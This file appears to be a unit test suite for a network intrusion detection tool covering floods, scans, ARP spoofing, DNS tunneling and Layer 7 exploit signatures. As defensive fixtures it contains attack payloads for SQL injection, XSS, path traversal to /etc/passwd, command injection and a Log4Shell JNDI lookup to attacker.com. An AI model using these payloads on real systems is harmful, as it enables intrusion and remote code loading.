"""
AetherScope: Automated Detection & Database Test Suite
=====================================================
Unit tests for sliding-window anomaly detection logic, dynamic statistical
Welford estimators, Z-score deviation triggers, historical timestamp handling,
BANDWIDTH_SPIKE, baseline poisoning defense, cooldown deduplication, pruning,
reset, Layer 7 DPI (DNS Tunneling, SQLi, XSS, Path Traversal, Command Injection,
Log4Shell, Password/API Token/JWT leaks), and SQLite persistence.
Compatible with both pytest and python -m unittest.
"""

import math
import shutil
import tempfile
import time
import unittest
from pathlib import Path

from aetherscope.config import AnomalyThresholds, BaselineConfig, DPIConfig
from aetherscope.database import DatabaseManager
from aetherscope.detector import (
    AnomalyDetector,
    OnlineWelfordEstimator,
    calculate_shannon_entropy,
    extract_dns_subdomain,
)


class TestOnlineWelfordEstimator(unittest.TestCase):
    """Tests online numerical statistical estimation."""

    def test_welford_mean_and_variance(self) -> None:
        """Validates that Welford's algorithm calculates accurate mean and std dev."""
        estimator = OnlineWelfordEstimator(ewma_alpha=0.1)
        values = [10.0, 12.0, 23.0, 23.0, 16.0, 23.0, 21.0, 16.0]

        for val in values:
            estimator.update(val)

        expected_mean = sum(values) / len(values)
        self.assertTrue(math.isclose(estimator.mean, expected_mean, rel_tol=1e-3))
        self.assertGreater(estimator.std_dev, 0.0)

        z = estimator.z_score(expected_mean)
        self.assertLess(abs(z), 0.5)

        z_outlier = estimator.z_score(100.0)
        self.assertGreater(z_outlier, 5.0)


class TestLayer7DPIEngine(unittest.TestCase):
    """Tests Deep Packet Inspection (DPI) and Layer 7 Threat Detection."""

    def setUp(self) -> None:
        self.thresholds = AnomalyThresholds(
            sliding_window_seconds=5.0,
            cleanup_interval_seconds=1.0,
            alert_cooldown_seconds=3.0,
            syn_flood_min_syn_count=10,
            syn_ack_ratio_threshold=2.5,
            syn_rate_per_sec_threshold=5.0,
            port_scan_distinct_ports_threshold=5,
            port_scan_window_seconds=5.0,
            volume_spike_multiplier=2.5,
            volume_spike_min_packets=10,
            ewma_alpha=0.3,
        )
        self.baseline_cfg = BaselineConfig(
            dynamic_mode_enabled=True,
            learning_period_seconds=1.0,
            min_learning_samples=5,
            zscore_warning_threshold=2.5,
            zscore_critical_threshold=4.0,
            ewma_decay_alpha=0.1,
        )
        self.dpi_cfg = DPIConfig(
            dpi_enabled=True,
            dns_entropy_threshold=3.5,
            dns_query_len_threshold=40,
            enable_exploit_signatures=True,
            enable_credential_leak_detection=True,
        )
        self.detector = AnomalyDetector(
            thresholds=self.thresholds,
            baseline_cfg=self.baseline_cfg,
            dpi_cfg=self.dpi_cfg,
        )

    def test_shannon_entropy_and_subdomain_extraction(self) -> None:
        """Validates entropy calculation and subdomain parsing helper."""
        low_entropy = calculate_shannon_entropy("aaaaaaaaaa")
        high_entropy = calculate_shannon_entropy("a8f3b9c0192e48b1104e7a")

        self.assertEqual(low_entropy, 0.0)
        self.assertGreater(high_entropy, 3.0)

        self.assertEqual(
            extract_dns_subdomain("a8f3.tunnel.exfil-c2.net."),
            "a8f3.tunnel",
        )
        self.assertEqual(extract_dns_subdomain("google.com"), "google")
        self.assertEqual(extract_dns_subdomain(""), "")

    def test_dns_tunneling_detection_and_cdn_allowlist(self) -> None:
        """High-entropy DNS tunnel triggers alert, while low-entropy long CDN domain does not."""
        now = time.time()
        tunnel_domain = "a8f3b9c0192e48b1104e7a889b.tunnel.exfil-c2.net"

        alerts = self.detector.process_packet({
            "timestamp": now,
            "src_ip": "192.168.1.188",
            "dst_ip": "8.8.8.8",
            "protocol": "UDP",
            "src_port": 53535,
            "dst_port": 53,
            "length": 120,
            "dns_query": tunnel_domain,
        })

        self.assertGreaterEqual(len(alerts), 1)
        dns_alert = alerts[0]
        self.assertEqual(dns_alert["alert_type"], "DNS_TUNNELING_EXFILTRATION")
        self.assertEqual(dns_alert["source_ip"], "192.168.1.188")
        self.assertGreaterEqual(dns_alert["details"]["shannon_entropy"], 3.5)

        # Low-entropy long legitimate CDN/AWS domain (>= 64 chars) should not trigger false positive
        benign_cdn = "aaaa-bbbb-cccc-dddd-eeee-aaaa-bbbb-cccc-dddd-eeee-aaaa-bbbb-cccc.cloudfront.net"
        self.assertGreaterEqual(len(benign_cdn), 64)
        self.assertLess(calculate_shannon_entropy(extract_dns_subdomain(benign_cdn)), 3.0)
        benign_alerts = self.detector.process_packet({
            "timestamp": now + 0.1,
            "src_ip": "192.168.1.199",
            "dst_ip": "8.8.8.8",
            "protocol": "UDP",
            "src_port": 53536,
            "dst_port": 53,
            "length": 140,
            "dns_query": benign_cdn,
        })
        self.assertEqual(benign_alerts, [])

    def test_web_exploit_signatures(self) -> None:
        """Detects SQLi, XSS, Path Traversal, Command Injection, and Log4Shell."""
        now = time.time()
        cases = [
            (
                "10.0.0.133",
                "GET /user?id=1' UNION SELECT username, password FROM users-- HTTP/1.1\r\nHost: target.local",
                "WEB_EXPLOIT_SQL_INJECTION",
                "WARNING",
            ),
            (
                "10.0.0.134",
                "GET /search?q=<script>alert(document.cookie)</script> HTTP/1.1\r\nHost: target.local",
                "WEB_EXPLOIT_CROSS_SITE_SCRIPTING",
                "WARNING",
            ),
            (
                "10.0.0.135",
                "GET /download?file=../../../../etc/passwd HTTP/1.1\r\nHost: target.local",
                "WEB_EXPLOIT_PATH_TRAVERSAL",
                "WARNING",
            ),
            (
                "10.0.0.136",
                "POST /ping HTTP/1.1\r\nHost: target.local\r\n\r\nip=127.0.0.1; whoami",
                "WEB_EXPLOIT_COMMAND_INJECTION",
                "CRITICAL",
            ),
            (
                "10.0.0.150",
                "GET /login HTTP/1.1\r\nUser-Agent: ${jndi:ldap://attacker.com/evil}\r\n\r\n",
                "WEB_EXPLOIT_LOG4SHELL_JNDI",
                "CRITICAL",
            ),
        ]

        for idx, (src_ip, payload, expected_type, expected_sev) in enumerate(cases):
            alerts = self.detector.process_packet({
                "timestamp": now + idx,
                "src_ip": src_ip,
                "dst_ip": "10.0.0.1",
                "protocol": "TCP",
                "src_port": 45000 + idx,
                "dst_port": 80,
                "length": 250,
                "tcp_flags": "PA",
                "payload_text": payload,
            })
            self.assertEqual(len(alerts), 1, f"Expected 1 alert for {expected_type}")
            self.assertEqual(alerts[0]["alert_type"], expected_type)
            self.assertEqual(alerts[0]["severity"], expected_sev)

    def test_credential_api_token_and_jwt_leak_detection(self) -> None:
        """Detects cleartext password, API token, and JWT Bearer leaks with redaction."""
        now = time.time()
        cases = [
            (
                "192.168.1.75",
                "POST /api/login HTTP/1.1\r\n\r\nusername=admin&password=SuperSecretPassword123",
                "DATA_LEAK_CLEARTEXT_PASSWORD",
                "SuperSecret",
            ),
            (
                "192.168.1.76",
                "GET /v1/data?api_key=sk_live_9876543210abcdef HTTP/1.1\r\nHost: api.local\r\n\r\n",
                "DATA_LEAK_API_TOKEN_LEAK",
                "9876543210",
            ),
            (
                "192.168.1.77",
                "GET /me HTTP/1.1\r\nAuthorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U\r\n\r\n",
                "DATA_LEAK_JWT_BEARER_TOKEN",
                "dozjgNryP4J3jVmN",
            ),
        ]

        for idx, (src_ip, payload, expected_type, secret_fragment) in enumerate(cases):
            alerts = self.detector.process_packet({
                "timestamp": now + idx,
                "src_ip": src_ip,
                "dst_ip": "192.168.1.1",
                "protocol": "TCP",
                "src_port": 50000 + idx,
                "dst_port": 80,
                "length": 220,
                "tcp_flags": "PA",
                "payload_text": payload,
            })
            self.assertEqual(len(alerts), 1, f"Expected 1 alert for {expected_type}")
            self.assertEqual(alerts[0]["alert_type"], expected_type)
            self.assertNotIn(secret_fragment, alerts[0]["details"]["redacted_token"])


class TestAnomalyDetector(unittest.TestCase):
    """Tests Layer 4 anomalies, historical replay, poisoning defense, cooldown, pruning, and reset."""

    def setUp(self) -> None:
        self.thresholds = AnomalyThresholds(
            sliding_window_seconds=5.0,
            cleanup_interval_seconds=1.0,
            alert_cooldown_seconds=3.0,
            syn_flood_min_syn_count=10,
            syn_ack_ratio_threshold=2.5,
            syn_rate_per_sec_threshold=5.0,
            port_scan_distinct_ports_threshold=5,
            port_scan_window_seconds=5.0,
            volume_spike_multiplier=2.5,
            volume_spike_min_packets=10,
            ewma_alpha=0.3,
        )
        self.baseline_cfg = BaselineConfig(
            dynamic_mode_enabled=True,
            learning_period_seconds=1.0,
            min_learning_samples=5,
            zscore_warning_threshold=2.5,
            zscore_critical_threshold=4.0,
            ewma_decay_alpha=0.1,
        )
        self.callback_alerts = []
        self.detector = AnomalyDetector(
            thresholds=self.thresholds,
            baseline_cfg=self.baseline_cfg,
            on_alert=self.callback_alerts.append,
        )

    def test_tcp_syn_flood_detection(self) -> None:
        """High SYN count with no ACKs should trigger TCP_SYN_FLOOD alert and invoke callback."""
        now = time.time()
        detected_alerts = []

        for i in range(20):
            alerts = self.detector.process_packet({
                "timestamp": now + (i * 0.02),
                "src_ip": "10.0.0.99",
                "dst_ip": "10.0.0.1",
                "protocol": "TCP",
                "src_port": 40000 + i,
                "dst_port": 443,
                "length": 60,
                "tcp_flags": "S",
            })
            detected_alerts.extend(alerts)

        self.assertGreaterEqual(len(detected_alerts), 1)
        syn_alert = detected_alerts[0]
        self.assertEqual(syn_alert["alert_type"], "TCP_SYN_FLOOD")
        self.assertEqual(syn_alert["source_ip"], "10.0.0.99")
        self.assertEqual(len(self.callback_alerts), len(detected_alerts))

    def test_port_scan_detection(self) -> None:
        """Probing multiple distinct destination ports should trigger PORT_SCAN alert."""
        now = time.time()
        detected_alerts = []
        scanner_ip = "172.16.0.45"

        ports = [21, 22, 23, 25, 80, 443, 8080, 3306]
        for idx, port in enumerate(ports):
            alerts = self.detector.process_packet({
                "timestamp": now + (idx * 0.05),
                "src_ip": scanner_ip,
                "dst_ip": "172.16.0.1",
                "protocol": "TCP",
                "src_port": 54321,
                "dst_port": port,
                "length": 60,
                "tcp_flags": "S",
            })
            detected_alerts.extend(alerts)

        self.assertGreaterEqual(len(detected_alerts), 1)
        scan_alert = detected_alerts[0]
        self.assertEqual(scan_alert["alert_type"], "PORT_SCAN")
        self.assertEqual(scan_alert["source_ip"], scanner_ip)

    def test_historical_timestamps_and_bandwidth_spike(self) -> None:
        """Historical PCAP timestamps calibrate baselines and trigger BANDWIDTH_SPIKE."""
        # Timestamps from 1 hour in the past
        base_ts = time.time() - 3600.0
        self.assertIsNone(self.detector.init_timestamp)
        self.assertFalse(self.detector.is_calibrated(now=base_ts))

        # Feed steady normal traffic over 10 seconds (2 packets every 0.5s -> ~4 pkts/s)
        ts = base_ts
        for i in range(22):
            self.detector.process_packet({
                "timestamp": ts,
                "src_ip": "192.168.1.10",
                "dst_ip": "192.168.1.1",
                "protocol": "TCP",
                "src_port": 41000 + (i % 5),
                "dst_port": 443,
                "length": 120,
                "tcp_flags": "A",
            })
            ts += 0.5

        self.assertEqual(self.detector.init_timestamp, base_ts)
        self.assertTrue(self.detector.is_calibrated(now=ts))
        status = self.detector.get_baseline_status(now=ts)
        self.assertEqual(status["state"], "ACTIVE_DEFENSE")
        self.assertGreaterEqual(status["samples_count"], 5)

        # Inject a high-rate bandwidth spike spanning > 1.5s so periodic eval runs
        spike_alerts = []
        for j in range(60):
            alerts = self.detector.process_packet({
                "timestamp": ts + (j * 0.03),
                "src_ip": "192.168.1.222",
                "dst_ip": "192.168.1.1",
                "protocol": "ICMP",
                "length": 1400,
            })
            spike_alerts.extend(alerts)

        bw_alerts = [a for a in spike_alerts if a["alert_type"] == "BANDWIDTH_SPIKE"]
        self.assertGreaterEqual(len(bw_alerts), 1)
        self.assertEqual(bw_alerts[0]["source_ip"], "NETWORK_WIDE")

    def test_baseline_poisoning_defense(self) -> None:
        """Outlier bursts > 4x mean are rejected from Welford baseline profiler updates."""
        base_ts = 1_700_000_000.0
        # Establish stable low-rate baseline: 1 packet every 1.6s
        last_ts = base_ts
        for i in range(12):
            last_ts = base_ts + (i * 1.6)
            self.detector.process_packet({
                "timestamp": last_ts,
                "src_ip": "10.0.1.10",
                "dst_ip": "10.0.1.1",
                "protocol": "ICMP",
                "length": 100,
            })

        samples_before = self.detector.pkt_rate_profiler.count
        mean_before = self.detector.pkt_rate_profiler.adaptive_mean
        self.assertGreaterEqual(samples_before, 5)

        # Send a sudden burst starting right after last_ts so >= 10 burst packets
        # accumulate in the window before the next 1.5s periodic evaluation fires.
        for j in range(1, 50):
            self.detector.process_packet({
                "timestamp": last_ts + (j * 0.04),
                "src_ip": "10.0.1.99",
                "dst_ip": "10.0.1.1",
                "protocol": "ICMP",
                "length": 1000,
            })

        # Sample count & baseline mean must NOT be poisoned by the outlier burst
        self.assertEqual(self.detector.pkt_rate_profiler.count, samples_before)
        self.assertAlmostEqual(self.detector.pkt_rate_profiler.adaptive_mean, mean_before, places=6)

    def test_alert_cooldown_pruning_and_reset(self) -> None:
        """Verifies cooldown deduplication, stale data pruning, and full reset."""
        now = 1_700_000_000.0
        sqli_pkt = {
            "timestamp": now,
            "src_ip": "10.2.3.4",
            "dst_ip": "10.2.3.1",
            "protocol": "TCP",
            "src_port": 55555,
            "dst_port": 80,
            "length": 200,
            "tcp_flags": "PA",
            "payload_text": "GET /?id=1 UNION SELECT 1,2,3 HTTP/1.1",
        }

        first = self.detector.process_packet(sqli_pkt)
        self.assertEqual(len(first), 1)

        # Within cooldown (3.0s) -> suppressed
        sqli_pkt_within = {**sqli_pkt, "timestamp": now + 1.0}
        second = self.detector.process_packet(sqli_pkt_within)
        self.assertEqual(second, [])

        # After cooldown expires (>= 3.0s) -> fires again
        sqli_pkt_after = {**sqli_pkt, "timestamp": now + 3.5}
        third = self.detector.process_packet(sqli_pkt_after)
        self.assertEqual(len(third), 1)

        # Advance far enough to trigger pruning of older sliding window entries
        self.detector.process_packet({
            "timestamp": now + 60.0,
            "src_ip": "10.2.3.99",
            "dst_ip": "10.2.3.1",
            "protocol": "ICMP",
            "length": 64,
        })
        self.assertEqual(len(self.detector.volume_window), 1)
        self.assertNotIn(("EXPLOIT_SQL_INJECTION", "10.2.3.4"), self.detector.alert_cooldown_map)

        # Reset clears all internal state
        self.detector.reset()
        self.assertIsNone(self.detector.init_timestamp)
        self.assertEqual(len(self.detector.volume_window), 0)
        self.assertEqual(len(self.detector.alert_cooldown_map), 0)
        self.assertEqual(self.detector.pkt_rate_profiler.count, 0)
        self.assertFalse(self.detector.is_calibrated())

    def test_url_encoded_evasion_and_tcp_stream_reassembly(self) -> None:
        """Detects URL-encoded exploits and multi-packet segmented TCP payloads."""
        now = 1_700_000_000.0

        # 1. URL-encoded SQL injection (%27%20UNION%20SELECT)
        encoded_sqli = self.detector.process_packet({
            "timestamp": now,
            "src_ip": "10.9.9.10",
            "dst_ip": "192.168.1.10",
            "protocol": "TCP",
            "src_port": 44111,
            "dst_port": 80,
            "length": 200,
            "tcp_flags": "PA",
            "payload_text": "GET /search?q=%27%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1",
        })
        self.assertEqual(len(encoded_sqli), 1)
        self.assertEqual(encoded_sqli[0]["alert_type"], "WEB_EXPLOIT_SQL_INJECTION")
        self.assertEqual(encoded_sqli[0]["details"]["inspection_source"], "URL_NORMALIZED")

        # 2. Segmented XSS split across two TCP packets on the same 4-tuple
        seg1 = self.detector.process_packet({
            "timestamp": now + 0.1,
            "src_ip": "10.9.9.11",
            "dst_ip": "192.168.1.10",
            "protocol": "TCP",
            "src_port": 44222,
            "dst_port": 80,
            "length": 120,
            "tcp_flags": "PA",
            "payload_text": "GET /comment?msg=<scr",
        })
        self.assertEqual(seg1, [])

        seg2 = self.detector.process_packet({
            "timestamp": now + 0.2,
            "src_ip": "10.9.9.11",
            "dst_ip": "192.168.1.10",
            "protocol": "TCP",
            "src_port": 44222,
            "dst_port": 80,
            "length": 140,
            "tcp_flags": "PA",
            "payload_text": "ipt>alert(1)</script> HTTP/1.1",
        })
        self.assertEqual(len(seg2), 1)
        self.assertEqual(seg2[0]["alert_type"], "WEB_EXPLOIT_CROSS_SITE_SCRIPTING")
        self.assertEqual(seg2[0]["details"]["inspection_source"], "TCP_STREAM_REASSEMBLED")

    def test_arp_spoofing_and_icmp_flood_detection(self) -> None:
        """Detects conflicting MACs on ARP (ARP Spoofing) and rapid ICMP bursts (ICMP Flood)."""
        now = 1_700_000_000.0

        # ARP Spoofing: IP 192.168.1.1 changes MAC from 00:11:22:33:44:55 to aa:bb:cc:dd:ee:ff
        arp1 = self.detector.process_packet({
            "timestamp": now,
            "src_ip": "192.168.1.1",
            "dst_ip": "192.168.1.255",
            "protocol": "ARP",
            "src_mac": "00:11:22:33:44:55",
            "length": 42,
        })
        self.assertEqual(arp1, [])

        arp2 = self.detector.process_packet({
            "timestamp": now + 1.0,
            "src_ip": "192.168.1.1",
            "dst_ip": "192.168.1.255",
            "protocol": "ARP",
            "src_mac": "aa:bb:cc:dd:ee:ff",
            "length": 42,
        })
        self.assertEqual(len(arp2), 1)
        self.assertEqual(arp2[0]["alert_type"], "ARP_SPOOFING")
        self.assertEqual(arp2[0]["severity"], "CRITICAL")

        # ICMP Flood: 30 rapid pings within sliding window
        icmp_alerts = []
        for idx in range(30):
            icmp_alerts.extend(
                self.detector.process_packet({
                    "timestamp": now + 2.0 + (idx * 0.05),
                    "src_ip": "10.0.0.210",
                    "dst_ip": "192.168.1.1",
                    "protocol": "ICMP",
                    "length": 98,
                })
            )
        floods = [a for a in icmp_alerts if a["alert_type"] == "ICMP_FLOOD"]
        self.assertGreaterEqual(len(floods), 1)
        self.assertEqual(floods[0]["source_ip"], "10.0.0.210")

    def test_ip_and_domain_allowlist(self) -> None:
        """Trusted IPs/CIDRs and allowlisted DNS domains must not raise alerts."""
        det = AnomalyDetector(
            thresholds=AnomalyThresholds(
                allowlist_ips=["10.50.0.0/24", "192.168.99.5"],
            ),
            dpi_cfg=DPIConfig(
                dpi_enabled=True,
                allowlist_domains=["trusted-cdn.net"],
            ),
        )
        now = 1_700_000_000.0

        # Allowlisted CIDR source sending SQLi payload -> suppressed
        res_ip = det.process_packet({
            "timestamp": now,
            "src_ip": "10.50.0.42",
            "dst_ip": "192.168.1.1",
            "protocol": "TCP",
            "src_port": 50000,
            "dst_port": 80,
            "length": 200,
            "tcp_flags": "PA",
            "payload_text": "GET /?q=1 UNION SELECT * FROM users--",
        })
        self.assertEqual(res_ip, [])

        # Allowlisted domain with high-entropy subdomain -> suppressed
        res_dom = det.process_packet({
            "timestamp": now + 0.1,
            "src_ip": "192.168.1.77",
            "dst_ip": "8.8.8.8",
            "protocol": "UDP",
            "src_port": 51111,
            "dst_port": 53,
            "length": 120,
            "dns_query": "a8f3b9c0192e48b1104e7a889b.assets.trusted-cdn.net",
        })
        self.assertEqual(res_dom, [])


class TestDatabaseManager(unittest.TestCase):
    """Tests SQLite persistence layer and query functions."""

    def setUp(self) -> None:
        self.test_dir = tempfile.mkdtemp()
        self.db_path = Path(self.test_dir) / "test_ps.db"
        self.db = DatabaseManager(db_path=self.db_path)

    def tearDown(self) -> None:
        shutil.rmtree(self.test_dir, ignore_errors=True)

    def test_bulk_packet_insert_and_dns_query(self) -> None:
        """Verifies bulk packet insertion with Layer 7 metadata."""
        now = time.time()
        sample_packets = [
            {
                "timestamp": now - 5,
                "src_ip": "192.168.1.20",
                "dst_ip": "8.8.8.8",
                "protocol": "UDP",
                "src_port": 53535,
                "dst_port": 53,
                "length": 128,
                "tcp_flags": "",
                "dns_query": "example.com",
                "payload_text": "",
            },
        ]

        inserted = self.db.bulk_insert_packets(sample_packets)
        self.assertEqual(inserted, 1)

        dns_records = self.db.get_recent_dns_queries(limit=10)
        self.assertEqual(len(dns_records), 1)
        self.assertEqual(dns_records[0]["dns_query"], "example.com")


if __name__ == "__main__":
    unittest.main()
